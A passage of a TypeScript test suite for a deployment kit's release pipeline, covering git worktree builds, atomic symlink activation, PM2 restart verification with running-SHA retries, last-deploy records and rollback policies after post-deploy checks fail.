import { describe, it, expect } from 'vitest';
import { createRequire } from 'module';
import { execSync } from 'child_process';
import { mkdtempSync, mkdirSync, writeFileSync, rmSync } from 'node:fs';
import { tmpdir } from 'node:os';
import path from 'node:path';

const require = createRequire(__filename);
const kit = require('../index.js') as typeof import('../index');
const release = require('../release.js');
const cli = require('../cli.js');
const { mergeConfig, DEFAULT_CONFIG } = kit;

const SHA = 'a1b2c3d4e5f60718293a4b5c6d7e8f9012345678'; // 40 hex

// A content-aware fake execFileSync for the release pipeline. Each capture() call in
// release.js needs a plausible answer (marker, SHA, timestamp, pm2 jlist, /proc cwd,
// df, mv --version, …); everything else returns ''. `fail` forces a thrown failure
// for any command containing one of its substrings (simulates a step erroring).
function makeReleaseRuntime(over: any = {}) {
  const cfg = {
    marker: '{"layout":"releases","version":1}',
    mvVersion: 'mv (GNU coreutils) 9.1',
    dfAvail: '99999999',
    ts: '20260710T090000Z',
    sha: SHA,
    builtSha: SHA,
    canonical: '/srv/app/releases/a1b2c3d4e5f6a1b2-20260710T090000Z',
    runningSha: SHA,
    restartTime: 5,
    backupId: '/var/lib/smarthome/backups/smarthome-20260710T090000Z.db.gpg', // absolute path, the real shape
    releasesList: 'a1b2c3d4e5f6a1b2-20260710T090000Z\n00000000aaaa-20260709T090000Z\n00000000bbbb-20260708T090000Z',
    currentLink: 'releases/00000000aaaa-20260709T090000Z',
    previousLink: 'releases/00000000bbbb-20260708T090000Z',
    tracked: '',
    stateContent: '', // what `cat .deploy-kit-state.json` returns (interrupted-deploy guard)
    pending: '', // stdout of the hooks.pendingMigrations probe ('check-pending')
    fail: [] as string[],
    // A command that exits non-zero but still printed something (key = substring
    // of the command, value = the stdout it leaves behind; `code` is the error code).
    failStdout: {} as Record<string, { stdout: string; stderr?: string; code?: string }>,
    ...over,
  };
  const calls: string[] = [];
  const inputs: Array<{ command: string; input: string | undefined }> = [];
  const execOptions: Array<{ command: string; options: any }> = [];
  // Model PM2 stop/start so the GATED, verified writer-stop can be exercised: a
  // `pm2 stop` marks apps stopped; a start/restart brings them back online.
  const stopped = new Set<string>();
  const execFileSync = (_file: string, args: string[], options: { input?: string } = {}) => {
    const cmd = args[args.length - 1];
    calls.push(cmd);
    inputs.push({ command: cmd, input: options.input });
    execOptions.push({ command: cmd, options });
    const failStdoutKey = Object.keys(cfg.failStdout).find((k) => cmd.includes(k));
    if (failStdoutKey) {
      const err: any = new Error(`fake failure with output: ${cmd}`);
      err.stdout = cfg.failStdout[failStdoutKey].stdout;
      err.stderr = cfg.failStdout[failStdoutKey].stderr;
      err.code = cfg.failStdout[failStdoutKey].code;
      err.status = 1;
      throw err;
    }
    if (cfg.fail.some((f: string) => cmd.includes(f))) {
      if (cfg.rejectedHookLeavesOnline && cfg.restartHook && cmd.includes(cfg.restartHook)) stopped.clear();
      const err: any = new Error(`fake failure: ${cmd}`);
      err.stdout = '';
      throw err;
    }
    if (/pm2 stop /.test(cmd)) { if (!cfg.stopIneffective) stopped.add('app'); return ''; }
    if (/pm2 (startOrRestart|start|restart)/.test(cmd)) { stopped.clear(); return ''; }
    if (cfg.restartHook && cmd.includes(cfg.restartHook)) { stopped.clear(); return ''; }
    if (cmd.includes('cat') && cmd.includes('deploy-kit-state.json')) return cfg.stateContent;
    if (cmd.includes('.deploy-kit-layout')) return cfg.marker;
    if (cmd.includes('mv --version')) return cfg.mvVersion;
    if (cmd.includes('df -kP')) return cfg.dfAvail; // fake stands in for the awk-extracted avail column
    if (cmd.includes('date -u')) return cfg.ts;
    if (cmd.includes('rev-parse HEAD')) return cfg.builtSha;
    if (cmd.includes('rev-parse')) return cfg.sha;
    if (cmd.includes('readlink -f')) return cfg.canonical;
    if (cmd.includes('pm2 jlist')) {
      return JSON.stringify([{ name: 'app', pid: 111, pm2_env: { status: stopped.has('app') ? 'stopped' : 'online', restart_time: cfg.restartTime } }]);
    }
    if (cmd.includes('readlink ') && cmd.includes('/current')) return cfg.currentLink;
    if (cmd.includes('readlink ') && cmd.includes('/previous')) return cfg.previousLink;
    if (cmd.includes('ls -1')) return cfg.releasesList;
    if (cmd.includes('git ls-files')) return cfg.tracked;
    if (cmd.includes('get-running-sha')) return cfg.runningSha;
    if (cmd.includes('run-backup')) return cfg.backupId;
    if (cmd.includes('check-pending')) return cfg.pending;
    if (cmd.includes('curl')) return '200';
    return '';
  };
  return { runtime: { execFileSync }, calls, inputs, execOptions, cfg };
}

const relConfig = (over: any = {}) => mergeConfig(DEFAULT_CONFIG, {
  host: 'app@pi',
  projectDir: '/srv/app',
  appNames: ['app'],
  dbBoundApps: ['app'],
  branch: 'master',
  // Keep auto-cut out of tests that aren't exercising it -- see
  // lock.test.ts's lockConfig comment.
  autoCut: false,
  ecosystemFile: 'shared/ecosystem.config.cjs',
  health: { attempts: 2, delaySeconds: 0 },
  hooks: {
    install: 'npm ci',
    build: 'npm run build',
    backup: 'run-backup',
    migrate: 'run-migrate',
    restore: 'run-restore',
  },
  layout: {
    type: 'releases',
    keepReleases: 4,
    sharedPaths: ['.env'],
    releaseChecks: [{ name: 'prisma-client-loads', command: 'check-prisma' }],
    runningShaCommand: 'get-running-sha',
  },
  ...over,
});

const FIXED_NOW = Date.parse("2026-07-10T09:00:00Z");
const ctx = (runtime: any) => ({ runtime, sleep: () => {}, now: () => FIXED_NOW });

const lastDeployWrites = (calls: string[]) => calls.filter((c) => c.includes('.deploy-kit-last-deploy.json.tmp'));
const lastDeployRecord = (command: string) => JSON.parse(/printf '%s' '(.*?)' > /.exec(command)![1]);

describe('release deploy — happy path', () => {
  it('builds inside the release, then flips current atomically', () => {
    const { runtime, calls } = makeReleaseRuntime();
    const result = release.deployRelease(relConfig(), {}, ctx(runtime));
    expect(result.steps).toEqual(
      ['materialize', 'shared', 'install', 'verify-pins', 'build', 'validate', 'backup', 'migrate', 'flip', 'health', 'prune'],
    );
    expect(result.sha).toBe(SHA);
    expect(result.release).toBe('a1b2c3d4e5f6-20260710T090000Z');
    const joined = calls.join('\n');
    // AC1: install/build run INSIDE the release dir, never in current.
    expect(calls.some((cmd) => /cd \/srv\/app\/releases\/.* npm ci/.test(cmd))).toBe(true);
    expect(calls.some((cmd) => /cd \/srv\/app\/current.*npm ci/.test(cmd))).toBe(false);
    // worktree materialized detached at the resolved SHA.
    expect(joined).toContain(`worktree add --detach /srv/app/releases/a1b2c3d4e5f6-20260710T090000Z ${SHA}`);
    // Fetch MUST use an explicit refspec so a `git clone --bare` repo (no configured
    // refspec) actually updates refs/heads/* — else it builds a stale sha (SMH-116).
    expect(joined).toContain("fetch --prune 'origin' '+refs/heads/*:refs/heads/*'");
    // atomic activation via mv -Tf onto current.
    expect(calls.some((cmd) => /mv -Tf .*\/srv\/app\/current/.test(cmd))).toBe(true);
    // ordering: install → build → stop → backup → migrate → flip.
    const idx = (s: string) => calls.findIndex((cmd) => cmd.includes(s));
    expect(idx('npm ci')).toBeLessThan(idx('npm run build'));
    expect(idx('npm run build')).toBeLessThan(idx('pm2 stop app'));
    expect(idx('pm2 stop app')).toBeLessThan(idx('run-backup'));
    expect(idx('run-backup')).toBeLessThan(idx('run-migrate'));
    expect(idx('run-migrate')).toBeLessThan(calls.findIndex((cmd) => /mv -Tf .*\/current/.test(cmd)));
  });

  it('resolves the SHA from refs/heads/<branch> when origin/<branch> does not exist (bare clone)', () => {
    // `git clone --bare` maps heads->heads: origin/master does NOT resolve (rev-parse
    // echoes the literal arg), but refs/heads/master does. Deploy must still succeed.
    const rt = makeReleaseRuntime();
    const runtime = {
      execFileSync: (_f: string, args: string[]) => {
        const cmd = args[args.length - 1];
        if (cmd.includes("rev-parse 'origin'/'master'")) return 'origin/master'; // unresolved
        if (cmd.includes("rev-parse refs/heads/'master'")) return SHA;
        return (rt.runtime.execFileSync as any)(_f, args);
      },
    };
    const result = release.deployRelease(relConfig(), {}, ctx(runtime));
    expect(result.sha).toBe(SHA);
    expect(result.steps).toContain('flip');
  });

  it('PKG-164: --sha materializes exactly that commit, through the same R plumbing as auto-cut', () => {
    const { runtime, calls } = makeReleaseRuntime();
    const result = release.deployRelease(relConfig(), { sha: SHA }, ctx(runtime));
    expect(result.sha).toBe(SHA);
    expect(result.steps).toContain('flip');
    const joined = calls.join('\n');
    expect(joined).toContain(`cat-file -e '${SHA}^{commit}'`);
    expect(joined).toContain(`merge-base --is-ancestor '${SHA}' refs/heads/'master'`);
    expect(joined).toContain(`worktree add --detach /srv/app/releases/a1b2c3d4e5f6-20260710T090000Z ${SHA}`);
  });

  it('PKG-164: merged-only guard aborts by name when --sha names a commit not on the deploy branch', () => {
    const rt = makeReleaseRuntime();
    const runtime = {
      execFileSync: (_f: string, args: string[]) => {
        const cmd = args[args.length - 1];
        if (cmd.includes(`merge-base --is-ancestor '${SHA}'`)) {
          const e: any = new Error('not merged');
          e.stdout = '';
          e.status = 1;
          throw e;
        }
        return (rt.runtime.execFileSync as any)(_f, args);
      },
    };
    expect(() => release.deployRelease(relConfig(), { sha: SHA }, ctx(runtime)))
      .toThrow(/is NOT an ancestor of refs\/heads\/master/);
  });

  it('prefers refs/heads over a STALE origin/<branch> (heads:heads fetch is authoritative)', () => {
    // If repo.git has a heads->remotes/origin refspec, origin/master is only updated by a
    // plain fetch — NOT our heads:heads fetch — so it can be stale after the remote moved.
    // refs/heads/master (force-updated by our fetch) is current and must win.
    const STALE = 'dead00000000dead00000000dead00000000dead';
    const rt = makeReleaseRuntime();
    const runtime = {
      execFileSync: (_f: string, args: string[]) => {
        const cmd = args[args.length - 1];
        if (cmd.includes("rev-parse 'origin'/'master'")) return STALE;       // stale remote-tracking ref
        if (cmd.includes("rev-parse refs/heads/'master'")) return SHA;      // current local head
        return (rt.runtime.execFileSync as any)(_f, args);
      },
    };
    const result = release.deployRelease(relConfig(), {}, ctx(runtime));
    expect(result.sha).toBe(SHA);       // current, NOT the stale origin sha
    expect(result.sha).not.toBe(STALE);
  });

  it('restarts from the stable ecosystem (never a baked release path) and verifies cwd', () => {
    const { runtime, calls } = makeReleaseRuntime();
    release.deployRelease(relConfig(), {}, ctx(runtime));
    expect(calls.some((cmd) => cmd.includes('pm2 startOrRestart /srv/app/shared/ecosystem.config.cjs'))).toBe(true);
    expect(calls.some((cmd) => cmd.includes('readlink -f /proc/111/cwd'))).toBe(true);
    expect(calls.some((cmd) => cmd.includes('get-running-sha'))).toBe(true);
  });

  it('runs post-deploy checks and delivery events after activation', () => {
    const { runtime, calls, inputs } = makeReleaseRuntime();
    const result = release.deployRelease(relConfig({
      postDeployChecks: [{ name: 'public-smoke', command: 'cd current && run-smoke', onFailure: 'rollback' }],
      deliveryEvent: { command: 'cd current && emit-event' },
    }), {}, ctx(runtime));
    expect(result.steps).toContain('post-check:public-smoke');
    expect(result.steps).toContain('delivery-event');
    expect(calls.some((command) => command.includes('cd /srv/app && cd current && run-smoke'))).toBe(true);
    expect(calls.some((command) => command.includes("cd /srv/app && export DEPLOY_KIT_SHARED_DIR='/srv/app/shared'; cd current && emit-event"))).toBe(true);
    const event = JSON.parse(inputs.find(({ command }) => command.includes('emit-event'))?.input ?? '{}');
    expect(event.backupReference).toBe('smarthome-20260710T090000Z.db.gpg');
    expect(JSON.stringify(event)).not.toContain('/var/lib/smarthome/backups');
  });

  it('delivery event command carries DEPLOY_KIT_SHARED_DIR set to the resolved shared/ path', () => {
    const { runtime, calls } = makeReleaseRuntime();
    release.deployRelease(relConfig({ deliveryEvent: { command: 'emit-event' } }), {}, ctx(runtime));
    expect(calls.some((cmd) => cmd.includes("export DEPLOY_KIT_SHARED_DIR='/srv/app/shared';") && cmd.includes('emit-event'))).toBe(true);
  });

  // Behavioural guard: a string assertion on the emitted command proves nothing
  // about whether the variable actually reaches the hook process. Real hooks are
  // COMPOUND commands whose FIRST word is `cd` (`cd current && set -a; . .env;
  // set +a; node script.js`) — `cd` is a REGULAR (non-special) shell builtin, so
  // a bare `VAR=x cmd1 && cmd2` assignment prefix only scopes VAR to cmd1 and
  // does not survive past it: verified live, `sh -c "FOO='bar' cd /tmp &&
  // node -e \"console.log(process.env.FOO)\""` prints `undefined`. (`set` is a
  // POSIX SPECIAL builtin whose prefixed assignment persists into the current
  // shell environment regardless of the export fix, so a test built around
  // `set -a` as the first command would pass even on the broken bare-assignment
  // code — verified: `sh -c "FOO='bar' set -a; true; set +a; node -e …"` prints
  // `bar` either way. Must lead with `cd`, matching real hooks, to be a real guard.)
  // This test runs the ACTUAL emitted command through a real shell, with a
  // child process at the tail of a `cd … && … ; node` chain reading the
  // variable, so it fails if the injection regresses to a bare assignment.
  it('DEPLOY_KIT_SHARED_DIR reaches a child process at the end of a real compound hook chain', () => {
    const { runtime, calls } = makeReleaseRuntime();
    release.deployRelease(relConfig({
      // Leads with `cd <dir> &&`, exactly like every real app's hook (e.g.
      // smarthome/cairn's `cd current && set -a; . .env; set +a; node …`).
      // The test's own cwd (which exists on the test machine) stands in for
      // the release's `current` symlink target.
      deliveryEvent: { command: `cd ${process.cwd()} && node -e "process.stdout.write(process.env.DEPLOY_KIT_SHARED_DIR || 'MISSING')"` },
    }), {}, ctx(runtime));
    const emitted = calls.find((cmd) => cmd.includes('DEPLOY_KIT_SHARED_DIR'));
    expect(emitted).toBeDefined();
    // `emitted` is the exact string deploy-kit hands `sh -c` on the real target
    // (already includes the `cd /srv/app && ` prefix runInDir adds); `/srv/app`
    // doesn't exist on the test machine, so swap in a real cwd for THAT `cd` too
    // -- same shell operators, same command shape, just a directory that exists.
    const shellCommand = (emitted as string).replace('cd /srv/app', `cd ${process.cwd()}`);
    const output = execSync(shellCommand, { shell: '/bin/sh', encoding: 'utf8' });
    expect(output).toBe('/srv/app/shared');
  });

  it('uses the shared db-backup JSON normalizer for release delivery events', () => {
    const backupId = JSON.stringify({
      created: {
        fullPath: '/var/lib/smarthome/backups/smarthome-20260710T090000Z.db.gpg',
        fileName: 'smarthome-20260710T090000Z.db.gpg',
      },
    });
    const { runtime, inputs } = makeReleaseRuntime({ backupId });

    release.deployRelease(relConfig({ deliveryEvent: { command: 'emit-event' } }), {}, ctx(runtime));

    const event = JSON.parse(inputs.find(({ command }) => command.includes('emit-event'))?.input ?? '{}');
    expect(event.backupReference).toBe('smarthome-20260710T090000Z.db.gpg');
    expect(JSON.stringify(event)).not.toContain('/var/lib/smarthome/backups');
  });

  // PKG-135 Finding 7: same non-gating-but-honest treatment as deploy.js's
  // legacy pipeline (Finding 4) — a broken announcement must never fail an
  // already-verified, already-activated release, but "reported" has to mean
  // something observable: a warning plus a delivery status on the result.
  it('a successful delivery event is reflected in the result, with no warning', () => {
    const { runtime } = makeReleaseRuntime();
    const warnings: string[] = [];
    const log = { ...kit.makeLogger(() => {}, () => {}), warning: (m: string) => warnings.push(m) };
    const result = release.deployRelease(relConfig({ deliveryEvent: { command: 'emit-event' } }), {}, { ...ctx(runtime), log });
    expect(result.deliveryEvent).toEqual({ delivered: true });
    expect(warnings.some((w) => /[Dd]elivery event/.test(w))).toBe(false);
  });

  it('a failing delivery event command warns, records delivered:false, and does NOT fail the release', () => {
    const { runtime } = makeReleaseRuntime({ fail: ['emit-event'] });
    const warnings: string[] = [];
    const log = { ...kit.makeLogger(() => {}, () => {}), warning: (m: string) => warnings.push(m) };
    const result = release.deployRelease(relConfig({ deliveryEvent: { command: 'emit-event' } }), {}, { ...ctx(runtime), log });
    expect(result.healthy).toBe(true); // non-gating: still a successful release
    expect(result.steps).toContain('delivery-event');
    expect(result.deliveryEvent).toEqual({ delivered: false });
    expect(warnings.some((w) => /[Dd]elivery event.*failed/.test(w))).toBe(true);
  });

  it('deliveryEvent is absent from the result entirely when not configured', () => {
    const { runtime } = makeReleaseRuntime();
    const result = release.deployRelease(relConfig(), {}, ctx(runtime));
    expect(result).not.toHaveProperty('deliveryEvent');
  });

  it('dispatches through the public deploy() when layout.type is releases', () => {
    const { runtime } = makeReleaseRuntime();
    const result = kit.deploy(relConfig(), {}, ctx(runtime));
    expect(result.release).toBe('a1b2c3d4e5f6-20260710T090000Z');
  });

  it('accepts a PID whose cwd is a SUBDIR of the release (real ecosystem shape)', () => {
    // smarthome-api runs with cwd <release>/packages/api, not the release root.
    const over: any = {};
    const rt = makeReleaseRuntime();
    const subdir = `${rt.cfg.canonical}/packages/api`;
    const runtime = {
      execFileSync: (_f: string, args: string[]) => {
        const cmd = args[args.length - 1];
        if (cmd.includes('readlink -f /proc/')) return subdir;
        return (rt.runtime.execFileSync as any)(_f, args);
      },
    };
    void over;
    expect(() => release.deployRelease(relConfig(), {}, ctx(runtime))).not.toThrow();
  });

  it('verifyActivation rejects a PID whose cwd is OUTSIDE the new release (stale process)', () => {
    const rt = makeReleaseRuntime();
    const runtime = {
      execFileSync: (_f: string, args: string[]) => {
        const cmd = args[args.length - 1];
        if (cmd.includes('readlink -f /proc/')) return '/srv/app/releases/old1-20260709T090000Z';
        return (rt.runtime.execFileSync as any)(_f, args);
      },
    };
    const v = release.verifyActivation(relConfig(), release.releasePaths(relConfig()), SHA, rt.cfg.canonical, ctx(runtime));
    expect(v.ok).toBe(false);
    expect(v.reason).toMatch(/not under/);
  });

  it('verifyActivation fails a crash loop (restart counts climbing across the settle window)', () => {
    let n = 0;
    const rt = makeReleaseRuntime();
    const runtime = {
      execFileSync: (_f: string, args: string[]) => {
        const cmd = args[args.length - 1];
        if (cmd.includes('pm2 jlist')) {
          n += 1;
          return JSON.stringify([{ name: 'app', pid: 111, pm2_env: { status: 'online', restart_time: 5 + n } }]);
        }
        return (rt.runtime.execFileSync as any)(_f, args);
      },
    };
    const v = release.verifyActivation(relConfig(), release.releasePaths(relConfig()), SHA, rt.cfg.canonical, ctx(runtime));
    expect(v.ok).toBe(false);
    expect(v.reason).toMatch(/crash loop/);
  });
});

// CAIRN-394: the running-SHA probe used to be sampled exactly ONCE after health
// came up. A restart is not instantaneous — right after `pm2 startOrRestart` the
// probe can briefly answer with the PREVIOUS release's SHA (the old worker still
// holding the port while PM2's scheduler respawns, or the app still serving
// startup state) — so the one-shot sample raced exactly the transition it
// existed to observe and rolled good deploys back. The probe is now retried
// under the SAME health attempts/delay policy, failing closed only when the
// window is exhausted.
describe('release deploy — running-SHA verification retries across a transient restart', () => {
  const OLD_SHA = 'deadbeefdeadbeefdeadbeefdeadbeefdead'; // the previous build's SHA

  // A probe that answers with the previous build's SHA for its first `staleFor`
  // observations (the transient startup/scheduler window), then with the
  // deployed SHA. Records every observation so a test can prove the sequence
  // really flapped first — otherwise a "retry succeeded" assertion is vacuous.
  // Intercepted probe calls are also pushed onto the inner runtime's `calls` so
  // command-sequence assertions still see them.
  const transientShaRuntime = (staleFor: number) => {
    const rt = makeReleaseRuntime();
    const observations: string[] = [];
    const runtime = {
      execFileSync: (f: string, args: string[]) => {
        const cmd = args[args.length - 1];
        if (cmd.includes('get-running-sha')) {
          rt.calls.push(cmd);
          const value = observations.length < staleFor ? OLD_SHA : SHA;
          observations.push(value);
          return value;
        }
        return (rt.runtime.execFileSync as any)(f, args);
      },
    };
    return { runtime, observations, calls: rt.calls, canonical: rt.cfg.canonical };
  };

  it('a SHA that converges mid-window verifies; the old one-shot sample would have failed', () => {
    // New behavior: retry across the window → ok.
    const { runtime, observations, canonical } = transientShaRuntime(2);
    const cfg = relConfig({ health: { attempts: 3, delaySeconds: 0 } });
    const v = release.verifyActivation(cfg, release.releasePaths(cfg), SHA, canonical, ctx(runtime));
    expect(v.ok).toBe(true);
    // The deploy really did flap first — the retry is what saved it.
    expect(observations).toEqual([OLD_SHA, OLD_SHA, SHA]);

    // OLD behavior, demonstrated directly: the same transient sequence under a
    // one-attempt policy (exactly what the pre-CAIRN-394 single sample saw)
    // fails the verification.
    const oneShot = transientShaRuntime(2);
    const oneShotCfg = relConfig({ health: { attempts: 1, delaySeconds: 0 } });
    const v1 = release.verifyActivation(oneShotCfg, release.releasePaths(oneShotCfg), SHA, oneShot.canonical, ctx(oneShot.runtime));
    expect(v1.ok).toBe(false);
    expect(oneShot.observations).toEqual([OLD_SHA]);
  });

  it('a transient SHA flap no longer rolls a good deploy back (full pipeline)', () => {
    const { runtime, observations, calls } = transientShaRuntime(1);
    const result = release.deployRelease(relConfig({ health: { attempts: 3, delaySeconds: 0 } }), {}, ctx(runtime));
    expect(result.healthy).toBe(true);
    expect(result.steps).toContain('health');
    expect(observations).toEqual([OLD_SHA, SHA]); // the flap really happened before verification passed
    // No recovery ran: exactly the one forward restart, exactly the one forward
    // flip of `current` (a verify failure would have flipped back and resumed
    // the previous release, as the sibling mismatch tests assert).
    expect(calls.filter((cmd) => cmd.includes('pm2 startOrRestart')).length).toBe(1);
    expect(calls.filter((cmd) => /mv -Tf .*\/current/.test(cmd)).length).toBe(1);
  });

  it('exhausting the retry window fails closed, naming the last observed SHA, the expected SHA, and the attempt count', () => {
    const rt = makeReleaseRuntime({ runningSha: OLD_SHA }); // never converges
    const cfg = relConfig({ health: { attempts: 3, delaySeconds: 0 } });
    const sleeps: number[] = [];
    const v = release.verifyActivation(cfg, release.releasePaths(cfg), SHA, rt.cfg.canonical, { runtime: rt.runtime, sleep: (s: number) => sleeps.push(s) });
    expect(v.ok).toBe(false);
    expect(v.reason).toContain('deadbeefdeadbeef'); // the LAST observed SHA, not a bare "mismatch"
    expect(v.reason).toContain('expected a1b2c3d4e5f6');
    expect(v.reason).toContain('after 3 attempts');
    // Bounded: the probe ran exactly `attempts` times (never an unbounded loop),
    // sleeping the health delay between attempts.
    expect(rt.calls.filter((cmd) => cmd.includes('get-running-sha')).length).toBe(3);
    expect(sleeps).toEqual([0, 0]);
  });

  it('a probe that fails outright on the final attempt names <none> as the last observation and still fails closed', () => {
    // First observation: the wrong SHA; then the probe command itself fails
    // (connection refused while the app restarts → capture() sees ''). The
    // diagnostic must name the LAST observation, not the earlier wrong one.
    const rt = makeReleaseRuntime({ runningSha: OLD_SHA });
    let probeCalls = 0;
    const runtime = {
      execFileSync: (f: string, args: string[]) => {
        const cmd = args[args.length - 1];
        if (cmd.includes('get-running-sha')) {
          probeCalls += 1;
          return probeCalls === 1 ? OLD_SHA : '';
        }
        return (rt.runtime.execFileSync as any)(f, args);
      },
    };
    const cfg = relConfig({ health: { attempts: 3, delaySeconds: 0 } });
    const v = release.verifyActivation(cfg, release.releasePaths(cfg), SHA, rt.cfg.canonical, ctx(runtime));
    expect(v.ok).toBe(false);
    expect(v.reason).toContain('reports SHA <none>');
    expect(v.reason).toContain('after 3 attempts');
  });
});

describe('release deploy — last-deploy record (PKG-189)', () => {
  const failingCheck = (onFailure: string) => ({ name: 'public-smoke', command: 'run-smoke', onFailure });

  it('writes exactly the contract fields at the app root after the done journal', () => {
    const { runtime, calls } = makeReleaseRuntime();
    release.deployRelease(relConfig({
      postDeployChecks: [{ name: 'public-smoke', command: 'run-smoke', onFailure: 'rollback' }],
    }), {}, ctx(runtime));
    const writes = lastDeployWrites(calls);
    expect(writes).toHaveLength(1);
    const record = lastDeployRecord(writes[0]);
    expect(Object.keys(record).sort()).toEqual(['finishedAt', 'layout', 'release', 'sha', 'version']);
    expect(record).toMatchObject({
      version: 1, sha: SHA, layout: 'release', release: 'a1b2c3d4e5f6-20260710T090000Z',
    });
    expect(writes[0]).toMatch(/chmod 640 .*\.deploy-kit-last-deploy\.json\.tmp\.\$\$ && mv -f /);
    expect(writes[0]).toContain('/srv/app/.deploy-kit-last-deploy.json');
    expect(calls.indexOf(writes[0])).toBeGreaterThan(calls.findIndex((c) => c.includes('run-smoke')));
  });

  it.each(['rollback', 'remain-active', 'manual'])('writes nothing when a post-deploy check fails under %s', (policy) => {
    const { runtime, calls } = makeReleaseRuntime({ fail: ['run-smoke'] });
    expect(() => release.deployRelease(relConfig({ postDeployChecks: [failingCheck(policy)] }), {}, ctx(runtime)))
      .toThrow(/public-smoke/);
    expect(lastDeployWrites(calls)).toEqual([]);
  });

  it('writes nothing when activation never verifies healthy (rolled back)', () => {
    const { runtime, calls } = makeReleaseRuntime({ fail: ['curl'] });
    expect(() => release.deployRelease(relConfig(), {}, ctx(runtime))).toThrow();
    expect(lastDeployWrites(calls)).toEqual([]);
  });

  it('warns but does not fail the deploy when the record cannot be written', () => {
    const { runtime, calls } = makeReleaseRuntime({ fail: ['.deploy-kit-last-deploy.json'] });
    const warnings: string[] = [];
    const log = { ...kit.makeLogger(() => {}, () => {}), warning: (m: string) => warnings.push(m) };
    const result = release.deployRelease(relConfig(), {}, { ...ctx(runtime), log });
    expect(result.healthy).toBe(true);
    expect(lastDeployWrites(calls)).toHaveLength(1);
    expect(warnings.some((m) => /Last-deploy record .* could not be written/.test(m))).toBe(true);
  });
});

describe('release deploy — post-deploy failure policy', () => {
  const failingCheck = (onFailure?: string) => ({
    name: 'public-smoke', command: 'run-smoke', ...(onFailure ? { onFailure } : {}),
  });

  it('ROLLBACK_RESTORE_RELEASE_CWD executes the rollback target hook instead of stale root or older release scripts', () => {
    const { runtime, calls, cfg } = makeReleaseRuntime({ fail: ['run-smoke'] });
    const root = mkdtempSync(path.join(tmpdir(), 'deploy-kit-restore-cwd-'));
    try {
      for (const [directory, marker] of [
        ['', 'STALE_ROOT'], [cfg.previousLink, 'OLDER_RELEASE'], [cfg.currentLink, 'ROLLBACK_TARGET'],
      ]) {
        const scripts = path.join(root, directory, 'scripts');
        mkdirSync(scripts, { recursive: true });
        writeFileSync(path.join(scripts, 'restore-fixture.sh'), `printf '${marker}:%s' "$DEPLOY_KIT_BACKUP_ID"\n`);
      }
      const config = relConfig();
      config.hooks.restore = 'bash scripts/restore-fixture.sh';
      config.postDeployChecks = [failingCheck('rollback')];
      expect(() => release.deployRelease(config, {}, ctx(runtime))).toThrow();
      const emitted = calls.find(command => command.includes('bash scripts/restore-fixture.sh'));
      expect(emitted).toBeDefined();
      const output = execSync(emitted!.replaceAll('/srv/app', root), { shell: '/bin/sh', encoding: 'utf8' });
      expect(output).toBe(`ROLLBACK_TARGET:${cfg.backupId}`);
    } finally {
      rmSync(root, { recursive: true, force: true });
    }
  });

  it('rejects a missing policy before acquiring the deploy lock', () => {
    const { runtime, calls } = makeReleaseRuntime();
    expect(() => release.deployRelease(relConfig({ postDeployChecks: [failingCheck()] }), {}, ctx(runtime)))
      .toThrow(/onFailure/);
    expect(calls).toEqual([]);
  });

  it('rolls code and migrated data back, verifies the previous release, journals the outcome, and emits failure', () => {
    const { runtime, calls, inputs, cfg } = makeReleaseRuntime({ fail: ['run-smoke'] });
    const config = relConfig({
      postDeployChecks: [failingCheck('rollback')],
      deliveryEvent: { command: 'emit-event' },
    });

    expect(() => release.deployRelease(config, {}, ctx(runtime)))
      .toThrow(/public-smoke \(policy: rollback\)/);

    const lastIndex = (needle: string) => calls.reduce((found, command, index) => (
      command.includes(needle) ? index : found
    ), -1);
    const flipBack = calls.findIndex((command) => command.includes(`ln -s ${cfg.currentLink} /srv/app/.dk-swap.$$.current`));
    expect(lastIndex('pm2 stop')).toBeLessThan(flipBack);
    expect(flipBack).toBeLessThan(lastIndex('run-restore'));
    expect(lastIndex('run-restore')).toBeLessThan(lastIndex('pm2 startOrRestart'));

    const event = JSON.parse(inputs.filter(({ command }) => command.includes('emit-event')).at(-1)?.input ?? '{}');
    expect(event).toMatchObject({
      status: 'failed', failedCheck: 'public-smoke', activeRelease: cfg.currentLink,
      recovery: { policy: 'rollback', outcome: 'rolled-back', verified: true },
    });
    expect(event.backupReference).toBe('smarthome-20260710T090000Z.db.gpg');
    expect(JSON.stringify(event)).not.toContain('/var/lib/smarthome/backups');
    expect(calls.join('\n')).toContain('post-deploy-rolled-back');
  });

  it('keeps a verified candidate active under remain-active and records a degraded event even when its sink fails', () => {
    const probe = makeReleaseRuntime();
    const { runtime, calls, inputs } = makeReleaseRuntime({ fail: ['run-smoke', 'emit-event'] });
    const warnings: string[] = [];
    const log = { ...kit.makeLogger(() => {}, () => {}), warning: (message: string) => warnings.push(message) };
    const config = relConfig({
      postDeployChecks: [failingCheck('remain-active')],
      deliveryEvent: { command: 'emit-event' },
    });

    expect(() => release.deployRelease(config, {}, { ...ctx(runtime), log }))
      .toThrow(/policy: remain-active/);
    expect(calls.some((command) => command.includes(`ln -s ${probe.cfg.currentLink} /srv/app/.dk-swap.$$.current`))).toBe(false);
    expect(calls.some((command) => command.includes('run-restore'))).toBe(false);
    const event = JSON.parse(inputs.filter(({ command }) => command.includes('emit-event')).at(-1)?.input ?? '{}');
    expect(event).toMatchObject({
      status: 'degraded', failedCheck: 'public-smoke', activeRevision: SHA,
      recovery: { policy: 'remain-active', outcome: 'remained-active', verified: true },
    });
    expect(calls.join('\n')).toContain('post-deploy-degraded');
    expect(warnings.some((message) => /on-host release journal/.test(message))).toBe(true);
  });

  it('records manual-decision-required without mutating code or data', () => {
    const probe = makeReleaseRuntime();
    const { runtime, calls, inputs } = makeReleaseRuntime({ fail: ['run-smoke'] });
    const config = relConfig({
      postDeployChecks: [failingCheck('manual')],
      deliveryEvent: { command: 'emit-event' },
    });
    expect(() => release.deployRelease(config, {}, ctx(runtime))).toThrow(/policy: manual/);
    expect(calls.some((command) => command.includes(`ln -s ${probe.cfg.currentLink} /srv/app/.dk-swap.$$.current`))).toBe(false);
    expect(calls.some((command) => command.includes('run-restore'))).toBe(false);
    const event = JSON.parse(inputs.filter(({ command }) => command.includes('emit-event')).at(-1)?.input ?? '{}');
    expect(event.recovery).toEqual({ policy: 'manual', outcome: 'manual-decision-required', verified: true });
    expect(calls.join('\n')).toContain('post-deploy-manual-decision');
  });

  it('journals and emits rollback-failed when the recovery pointer cannot be restored', () => {
    const probe = makeReleaseRuntime();
    const { runtime, calls, inputs } = makeReleaseRuntime({
      fail: ['run-smoke', `ln -s ${probe.cfg.currentLink} /srv/app/.dk-swap.$$.current`],
    });
    const config = relConfig({
